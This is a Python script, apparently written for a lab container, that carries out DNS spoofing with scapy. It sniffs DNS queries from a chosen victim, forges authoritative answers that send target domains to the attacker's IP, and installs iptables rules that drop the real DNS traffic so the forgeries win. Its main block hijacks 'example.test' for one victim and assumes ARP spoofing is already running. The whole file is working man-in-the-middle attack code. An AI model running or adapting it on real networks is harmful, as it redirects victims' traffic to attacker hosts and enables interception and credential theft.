import atexit
import signal
import subprocess

from scapy.all import *


def normalize_domain(name):
    if isinstance(name, bytes):
        name = name.decode(errors="ignore")
    return name.rstrip(".").lower()



# The container is configured with net.ipv4.ip_forward=1
# This means that all requests which arent for it would get forwarded to the right place, 
# We dont want that in the case of dns spoofing, so we disable it.

def dns_drop_specs(interface=None, victim_ip=None):
    specs = []
    for proto in ("udp", "tcp"):
        spec = []
        if interface:
            spec += ["-i", interface]
        if victim_ip:
            spec += ["-s", victim_ip]
        spec += ["-p", proto, "--dport", "53", "-j", "DROP"]
        specs.append(spec)
    return specs


def rule_exists(spec):
    return subprocess.run(
        ["iptables", "-C", "FORWARD", *spec],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    ).returncode == 0


def setup_dns_intercept(interface=None, victim_ip=None):
    try:
        for spec in dns_drop_specs(interface, victim_ip):
            if not rule_exists(spec):
                subprocess.run(["iptables", "-A", "FORWARD", *spec], check=True)
        print("Firewall: dropping real DNS in FORWARD")
    except (OSError, subprocess.CalledProcessError) as exc:
        print(f"Firewall: could not install DNS drop rules ({exc}) spoofing will have to win the race against the real resolver.")
        return

    # fixup at exit
    atexit.register(teardown_dns_intercept, interface, victim_ip)


def teardown_dns_intercept(interface=None, victim_ip=None):
    removed = False
    try:
        for spec in dns_drop_specs(interface, victim_ip):
            while rule_exists(spec):
                subprocess.run(["iptables", "-D", "FORWARD", *spec], check=False)
                removed = True
    except OSError:
        return
    if removed:
        print("Firewall: removed DNS drop rules.")


def is_dns_query(packet):
    return (
        packet.haslayer(DNS)
        and packet.haslayer(DNSQR)
        and packet[DNS].qr == 0
    )


def matches_target(packet, targets):

    if targets is None:
        return True

    qname = normalize_domain(packet[DNSQR].qname)
    return qname in {normalize_domain(t) for t in targets}


def build_dns_response(query, spoof_ip, ttl=60, interface=None):

    if interface is None:
        interface = conf.iface

    attacker_mac = get_if_hwaddr(interface)

    packet = (
        Ether(src=attacker_mac, dst=query[Ether].src)
        / IP(src=query[IP].dst, dst=query[IP].src)
        / UDP(sport=query[UDP].dport, dport=query[UDP].sport)
        / DNS(
            id=query[DNS].id,
            qr=1,
            aa=1,
            qd=query[DNS].qd,
            an=DNSRR(
                rrname=query[DNSQR].qname,
                type="A",
                ttl=ttl,
                rdata=spoof_ip,
            ),
        )
    )

    return packet


def install_signal_handlers():

    def _raise(signum, frame):
        raise KeyboardInterrupt

    try:
        signal.signal(signal.SIGINT, _raise)
        signal.signal(signal.SIGTERM, _raise)
    except ValueError:
        pass


def spoof_dns(spoof_ip, targets=None, interface=None, victim_ip=None, count=0,manage_firewall=True):
    """Sniff DNS queries and answer matching ones with spoof_ip.

    targets:         iterable of domains to hijack, or None for all domains.
    victim_ip:       only spoof queries coming from this source IP, if set.
    count:           number of packets to sniff before stopping (0 = forever).
    manage_firewall: disable net.ipv4.ip_forward=1.
    """
    if interface is None:
        interface = conf.iface

    bpf = "udp port 53"
    if victim_ip:
        bpf += f" and src host {victim_ip}"

    def handle(packet):
        if not is_dns_query(packet):
            return
        if not matches_target(packet, targets):
            return

        qname = normalize_domain(packet[DNSQR].qname)
        response = build_dns_response(packet, spoof_ip, interface=interface)
        sendp(response, iface=interface, verbose=False)
        print(f"Spoofed {qname} -> {spoof_ip} (sent to {packet[IP].src})")

    if manage_firewall:
        install_signal_handlers()
        setup_dns_intercept(interface, victim_ip)

    try:
        print(f"Listening for DNS queries on {interface} (targets={'all' if targets is None else list(targets)})")
        sniff(iface=interface, filter=bpf, prn=handle, store=False, count=count)
    finally:
        if manage_firewall:
            teardown_dns_intercept(interface, victim_ip)


if __name__ == "__main__":
    IFACE = "eth0"
    ATTACKER_IP = get_if_addr(IFACE)

    print(f"Attacker IP on {IFACE}: {ATTACKER_IP}")
    print("Hijacking example.test -> attacker. Requires ARP spoofing to be active.")

    spoof_dns(spoof_ip=ATTACKER_IP, targets=["example.test"], interface=IFACE, victim_ip="192.168.100.10")
